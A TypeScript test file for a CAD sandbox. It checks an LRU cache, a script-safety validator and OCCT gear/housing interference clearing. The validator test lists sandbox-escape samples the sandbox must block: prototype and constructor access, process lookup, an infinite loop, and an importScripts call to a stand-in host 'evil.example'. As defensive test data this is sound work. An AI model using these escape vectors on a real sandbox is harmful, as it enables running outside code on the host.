import assert from 'node:assert/strict';
import test from 'node:test';
import { LruCache } from './lruCache';
import { ensureOcctReady } from './occtKernel';
import {
  executeReplicadSandbox,
  validateReplicadScriptSafety,
} from './replicadSandbox';

test('LruCache enforces bounded capacity, LRU eviction order, and hit/miss metrics', () => {
  const cache = new LruCache<string>(3);
  cache.set('a', 'alpha');
  cache.set('b', 'beta');
  cache.set('c', 'gamma');
  assert.equal(cache.size, 3);

  // Access 'a' so 'b' becomes least-recently-used
  assert.equal(cache.get('a'), 'alpha');
  assert.equal(cache.get('missing'), undefined);

  // Inserting 'd' must evict 'b', keeping 'a', 'c', 'd'
  cache.set('d', 'delta');
  assert.equal(cache.size, 3);
  assert.equal(cache.has('b'), false);
  assert.equal(cache.get('a'), 'alpha');
  assert.equal(cache.get('c'), 'gamma');
  assert.equal(cache.get('d'), 'delta');

  const stats = cache.getStats();
  assert.equal(stats.hits, 4);
  assert.equal(stats.misses, 1);
  assert.equal(stats.evictions, 1);
  assert.equal(stats.maxEntries, 3);
});

test('validateReplicadScriptSafety blocks hardened escape vectors while allowing clean CAD scripts', () => {
  const blockedSamples = [
    'function build(rc) { for(;;) {} return rc.makeBoxAt(0,10,0,10,0,10); }',
    "function build(rc) { const x = rc['constructor']; return x; }",
    'function build(rc) { const x = rc["__proto__"]; return x; }',
    'function build(rc) { importScripts("https://evil.example/a.js"); return rc.makeBoxAt(0,1,0,1,0,1); }',
    'function build(rc) { return this["process"]; }',
  ];
  for (const sample of blockedSamples) {
    const res = validateReplicadScriptSafety(sample);
    assert.equal(res.safe, false, `Expected blocked script: ${sample}`);
  }

  const cleanScript = `
    function build(rc, params) {
      const box = rc.makeBoxAt(-20, 20, -20, 20, 0, 15);
      return [{ name: 'Block', shape: box }];
    }
  `;
  assert.equal(validateReplicadScriptSafety(cleanScript).safe, true);
});

test('Live OCCT 8.0 rc.autoClearInterference turns a clashing housing + internal spur gear into 0.0 mm³ interference', async () => {
  await ensureOcctReady();

  // First verify raw overlapping bodies trigger significant interference
  const clashingScript = `
    function build(rc) {
      const housing = rc.makeBoxAt(-30, 30, -25, 25, 0, 22);
      const gear = rc.makeSpurGear({ teeth: 14, moduleMm: 2.0, thicknessMm: 10, boreDiaMm: 8, origin: [0, 0, 6], axis: 'Z' });
      return [
        { name: 'Manifold Housing', shape: housing },
        { name: 'Internal Spur Gear', shape: gear },
      ];
    }
  `;
  const rawRes = executeReplicadSandbox(clashingScript);
  assert.equal(rawRes.bodies.length, 2);
  assert.ok(
    rawRes.pairwiseInterferenceMm3 > 1000,
    `Expected >1000 mm³ raw clash, got ${rawRes.pairwiseInterferenceMm3}`,
  );

  // Now clear the clash automatically with rc.autoClearInterference
  const clearedScript = `
    function build(rc) {
      let housing = rc.makeBoxAt(-30, 30, -25, 25, 0, 22);
      const gear = rc.makeSpurGear({ teeth: 14, moduleMm: 2.0, thicknessMm: 10, boreDiaMm: 8, origin: [0, 0, 6], axis: 'Z' });
      housing = rc.autoClearInterference(housing, gear, 0.35, 'gear_chamber_clearance');
      return [
        { name: 'Manifold Housing', shape: housing },
        { name: 'Internal Spur Gear', shape: gear },
      ];
    }
  `;
  const clearedRes = executeReplicadSandbox(clearedScript);
  assert.equal(clearedRes.bodies.length, 2);
  assert.equal(clearedRes.bodies[0].isValid, true);
  assert.equal(clearedRes.bodies[1].isValid, true);
  assert.equal(
    clearedRes.pairwiseInterferenceMm3,
    0,
    `Expected 0 mm³ interference after autoClearInterference, got ${clearedRes.pairwiseInterferenceMm3}`,
  );
  assert.ok(
    clearedRes.featureLedger.some(
      (e) => e.label === 'gear_chamber_clearance' && e.applied && e.volumeDeltaMm3 < -1000,
    ),
    'Expected featureLedger to record applied clearance pocket',
  );
});
